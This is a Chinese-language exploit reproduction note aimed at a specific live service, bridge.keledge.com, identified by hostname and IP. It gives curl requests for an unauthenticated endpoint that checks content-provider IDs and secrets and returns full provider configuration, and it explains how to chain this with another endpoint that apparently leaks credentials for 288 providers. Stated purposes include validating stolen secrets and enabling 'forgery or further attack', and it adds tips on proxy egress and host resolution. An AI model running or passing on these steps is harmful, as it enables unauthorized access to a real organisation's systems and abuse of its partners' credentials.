# bridge.keledge.com /transfer/aqr/validate 免签名内容提供方凭据校验 oracle（正确凭据返回完整档案，错误凭据可区分）

## 前置条件
- 无需任何账号 / 登录态 / 签名参数 / Token，目标 https://bridge.keledge.com（220.181.178.10）可达即可。
- 该接口与 /transfer/v1/api/*（见知识库 code=keledge-bridge-transfer-v1-api-sign-skip-full-gateway-unauth）同属内部网桥，同样完全跳过 AppId+SHA1 签名校验。
- 需要一个有效的 (AqrId, Secret) 对：可从 /transfer/v1/api/aqr/list（免鉴权泄露 288 家内容提供方明文凭据）批量取得；其中 Secret 即本接口的 password 形参。

## 复现请求（无签名 / 无登录态，直接 curl）

### 1) 正确凭据 → 返回内容提供方完整档案
```
curl -sk -X POST 'https://bridge.keledge.com/transfer/aqr/validate' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'id=<AqrId>&password=<Secret>'
```
判据：HTTP 200 且 body 为
```
{"Success":true,"Code":200,"Description":"成功","Data":{"Title":"<内容提供方名>","SerialNumber":"<REDACTED>","Secret":"<REDACTED>","ContentProviderId":<数字>,"AqrId":"<AqrId>","VerifyUrl":"http://dcdgateway.keledge.com","VerifyPort":80,"RSAPublicKey":null,"IsNewAuthorize":true,"Type":7,"Id":<数字>,"ExternalId":"<uuid>"}}
```
Data 内泄露：Title（提供方名称）、SerialNumber、Secret、ContentProviderId、AqrId、VerifyUrl/VerifyPort、RSAPublicKey、Type、Id、ExternalId 等完整配置。

### 2) 错误凭据 → 可区分的 Code 22（构成凭据强度校验 oracle）
```
curl -sk -X POST 'https://bridge.keledge.com/transfer/aqr/validate' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -d 'id=<AqrId>&password=wrong'
```
判据：HTTP 200 且 body 为
```
{"Success":false,"Code":22,"Description":"验证失败"}
```

### 3) 形参名 / 校验顺序泄露
- 缺 password：`-d 'id=<AqrId>'` → `{"Success":false,"Code":14,"Description":"password 不能为空"}`
- 缺 id：`-d 'password=x'` → `{"Success":false,"Code":14,"Description":"id 不能为空"}`

## 用途
1. 凭据校验 oracle：对 /transfer/v1/api/aqr/list 泄露的 288 家内容提供方 Secret 做在线正确性验证（Code 200=命中，Code 22=错误），交叉印证凭据真实有效。
2. 换取任意内容提供方完整配置：只要持有任一有效 (AqrId, Secret)，即可拉取该提供方的 Title/SerialNumber/VerifyUrl/RSAPublicKey/ContentProviderId 等，用于后续对接、伪造或进一步攻击。

## 失败常见原因
- 目标不可达：走记录代理出口，必要时 --resolve bridge.keledge.com:443:220.181.178.10。
- 必须 POST + application/x-www-form-urlencoded；GET 或 JSON body 不会命中该路由。
- 必须带 Host: bridge.keledge.com（网桥按 Host 路由）。
- id/password 为空时先返回 Code 14，不会进入校验逻辑；password 错误返回 Code 22，不会泄露档案。
- 泄露的真实 Secret/SerialNumber 已脱敏，复用时按结构重新抓取。